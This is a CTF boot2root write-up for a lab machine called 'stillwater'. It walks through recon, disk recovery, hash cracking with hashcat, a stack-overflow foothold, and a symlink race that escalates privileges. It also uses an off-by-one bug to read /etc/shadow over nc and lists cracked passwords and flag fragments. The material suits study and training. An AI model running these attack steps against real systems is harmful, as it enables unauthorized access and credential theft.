# 29-stillwater

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5A4BFC2BE7F92F8D`
> Repository: hax1ng/null-origin-ctf-2026
> Original path: boot2root/29-stillwater/README.md
> Source: https://github.com/hax1ng/null-origin-ctf-2026/blob/57584281593077d9fa43d9607d8e3ee7b9d4030a/boot2root/29-stillwater/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

The service has been running, untouched, for a very long time. StillWater is the third machine in the chain. It isn't one magic exploit — it's a long chain of small, believable mistakes. Opening its root seal also requires 28-blackdamp's root flag.

## Concept

Reproduce the documented solution for 29-stillwater and recover the flag.

## Objective

Reproduce the documented solution for 29-stillwater and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 10/10 snippets parsed; none executed.

## Indicators

- Recon & Initial Analysis
- 1. Recover the flooded office disk
- 2. The password policy → tiny keyspaces (`make_candidates.py`)
- 3. Low-priv shell via the telemetry stack overflow (`exploit_stillwater.py`)

## Tools

nmap, netcat, python, file, hashcat

## Phases

### recon: Recon & Initial Analysis

The web page openly lists downloads and even describes a damaged disk: Decoy warning: the maintenance image contains  — not the flag. Real flags live in the encrypted "seal" files.

```bash
export IP=
nmap -Pn -p- -sC -sV "$IP"
```

**Expected:** 22/tcp    SSH
80/tcp    public file share
7742/tcp  sump control head
9021/tcp  telemetry ingest
9022/tcp  float gauge
...
survey-office.img   recovered office disk; front damaged, backup superblocks intact
pit-records.tar.gz  old pit records
levelbook-2019.7z   password-protected old levelbook
maint-chroot.tar.gz a maintenance filesystem
stillwaterd         the telemetry binary currently running on port 9021

### exploitation: 1. Recover the flooded office disk

survey-office.img has ~1 MiB of junk prepended and its primary superblock gone. Strip the prefix and read it through a backup superblock with debugfs (no root/mount needed): Recovered goodies: CREDENTIAL-STANDARD.txt, PERSONNEL-EXTRACT.txt, fragment-1.txt (FRAG1=e94837b2225e9dbf), and gauge.key (d12a01c4...ee9b8e).

```bash
dd if=loot/survey-office.img of=survey.ext bs=1M skip=1
debugfs -b 1024 -s 8193 survey.ext      # 8193 = backup sb at this size (9217 before the trim)
# debugfs: rdump / survey-recovered
```

### analysis: 2. The password policy → tiny keyspaces (`make_candidates.py`)

Same chain-wide policy: transformed word + 2-digit seam + 3-digit shot + marker. Personnel rows: Word + seam + class are fixed, so each crack is just 1000×6 = 6000 candidates:

```bash
python3 make_candidates.py wellflash 52 staff > root-candidates.txt
```

**Expected:** account   holder           seam  class
bundle    sallowthwaite    17    bundle
gauge     keldsough        28    contractor
sluice    quagwood         28    staff
root      wellflash        52    staff

### exploitation: 3. Low-priv shell via the telemetry stack overflow (`exploit_stillwater.py`)

The stillwaterd binary (static, non-PIE, not stripped) reads 0x320 bytes into a 256-byte stack buffer and ships a field_recovery_shell(fd) that dup2()s the socket to stdio and execs /bin/sh. Return address is 264 bytes in; the client socket is fd 5: As svc, /opt/pumps/drain.tmpl reveals that a daemon pumpcycled rebuilds cycle.d/drain.sh each minute and leaves it gauge-group-writable for four seconds before closing and running it as pumpop. Hold that thought.

```bash
python3 exploit_stillwater.py "$IP" 'id'     # -> uid=1001(svc)
```

**Expected:** 0x40119d  field_recovery_shell
0x4011f6  pop rdi ; pop rsi ; pop rdx ; ret
0x4011f9  ret

### analysis: 5. Crack the bundle + gauge key

That password is also the passphrase on the gauge SSH key: gauge lands in a restricted shell swsh (prompt pump$): metacharacters/paths rejected, tiny allowlist (cat cksum date du fold flock grep head help id logger ls nl pwd sleep sort stat tail uniq uptime wc whoami exit). But SFTP is still available, and sort -o can write a file.

```bash
hashcat -m 1800 bundle.hash bundle-candidates.txt   # -> sw-sallowthwaite17661&
7z x -p'sw-sallowthwaite17661&' sump-survey.7z -osump-survey
hashcat -m 1800 gauge.hash gauge-candidates.txt     # -> K3ld50ugh28885%  (Keldsough -> K3ld50ugh)
```

### analysis: 5. Crack the bundle + gauge key (command 2)

That password is also the passphrase on the gauge SSH key: gauge lands in a restricted shell swsh (prompt pump$): metacharacters/paths rejected, tiny allowlist (cat cksum date du fold flock grep head help id logger ls nl pwd sleep sort stat tail uniq uptime wc whoami exit). But SFTP is still available, and sort -o can write a file.

```bash
chmod 600 sump-survey/id_ed25519
ssh -i sump-survey/id_ed25519 gauge@$IP
```

### analysis: 6. gauge → pumpop (symlink + `sort -o` race)

Plan: upload a payload via SFTP, make a symlink target → the live drain script, then during the 4-second window run sort -o target payload so sort follows the symlink and overwrites the privileged script; pumpcycled then runs it as pumpop. The payload (two lines, so sort can't scramble it) installs the gauge key's public half into pumpop's authorized_keys. Fire the race just before the minute boundary: Then: ssh -i sump-survey/id_ed25519 pumpop@$IP → uid=1003(pumpop).

**Expected:** sftp> put payload payload
sftp> symlink /opt/pumps/cycle.d/drain.sh target
...
pump$ sort -o target payload        # repeat across the window

### analysis: 7. Fragment 2 + user seal (`levels_parse.py`)

pumpop can read /var/lib/stillwater/levels.dat (96-byte records). Exactly one record has an *impossible* negative level, and its note carries FRAG2=b685186c466bd2ce:

```bash
ssh -i sump-survey/id_ed25519 pumpop@$IP 'cat /var/lib/stillwater/levels.dat' > levels.dat
python3 levels_parse.py levels.dat
/usr/local/bin/unseal-user e94837b2225e9dbf b685186c466bd2ce
# ->
```

### analysis: 8. Fragment 3 via the sluice off-by-one (loopback 7743)

Five log slots (0–4), but the GET bounds check accepts slot 5, which lands on the session-label pointer — so LABEL + GET 5 opens an arbitrary file as root:

```bash
nc 127.0.0.1 7743        # AUTH sluice ; crack sluice.vfy -> Quagwood28873@
```

### analysis: 8. Fragment 3 via the sluice off-by-one (loopback 7743) (command 2)

Five log slots (0–4), but the GET bounds check accepts slot 5, which lands on the session-label pointer — so LABEL + GET 5 opens an arbitrary file as root:

```bash
printf 'AUTH sluice Quagwood28873@\nLABEL /etc/stillwater/seal.frag3\nGET 5\nQUIT\n' | nc 127.0.0.1 7743
# -> FRAG3=d70f14ea164169a1
printf 'AUTH sluice Quagwood28873@\nLABEL /etc/shadow\nGET 5\nQUIT\n' | nc 127.0.0.1 7743
hashcat -m 1800 root.hash root-candidates.txt      # -> Wellflash52199%
```

### exploitation: Exploitation Walkthrough

Fragments concatenate (numerical order) into the 24-byte seed e94837b2225e9dbfb685186c466bd2ced70f14ea164169a1. The live sump-cycle code is a reversible HOTP (cycle_code.py). The -c chain key is 28-blackdamp's root flag: unseal also checks the current boot's logged boot ID, so an offline disk mount won't open the real seal. Offline shortcut used while finishing the chain: because the root password feeds the seal key directly, you can brute-force the 6000 candidates against the root seal itself (

```bash
CODE=$(python3 cycle_code.py)
/usr/local/bin/unseal \
  -s e94837b2225e9dbfb685186c466bd2ced70f14ea164169a1 \
  -o "$CODE" \
  -c '' \
  -p 'Wellflash52199%'
# ->
```

## Lessons Learned

- Backup superblocks (debugfs -b 1024 -s ) recover an ext filesystem with no mount and no root.
- A company password formula collapses each account to a 6000-item keyspace.
- A classic non-PIE stack overflow plus a built-in shell function is the easiest foothold imaginable.
- Two services trusting synchronized, predictable measurements as "authentication" is not authentication.
- A restricted shell that still exposes SFTP, symlinks, and a file-writing sort is not restricted.
- A "physically impossible" sensor record is exactly where a designer hides a secret.
- An off-by-one array index can turn a session label into an arbitrary filename.
- Reversible time codes and boot-id checks are gates, not key material — don't let them convince you the live VM is mandatory for the crypto.

## Source

- Repository: `hax1ng/null-origin-ctf-2026`
- Path: `boot2root/29-stillwater/README.md`
- Commit: `57584281593077d9fa43d9607d8e3ee7b9d4030a`
- URL: https://github.com/hax1ng/null-origin-ctf-2026/blob/57584281593077d9fa43d9607d8e3ee7b9d4030a/boot2root/29-stillwater/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
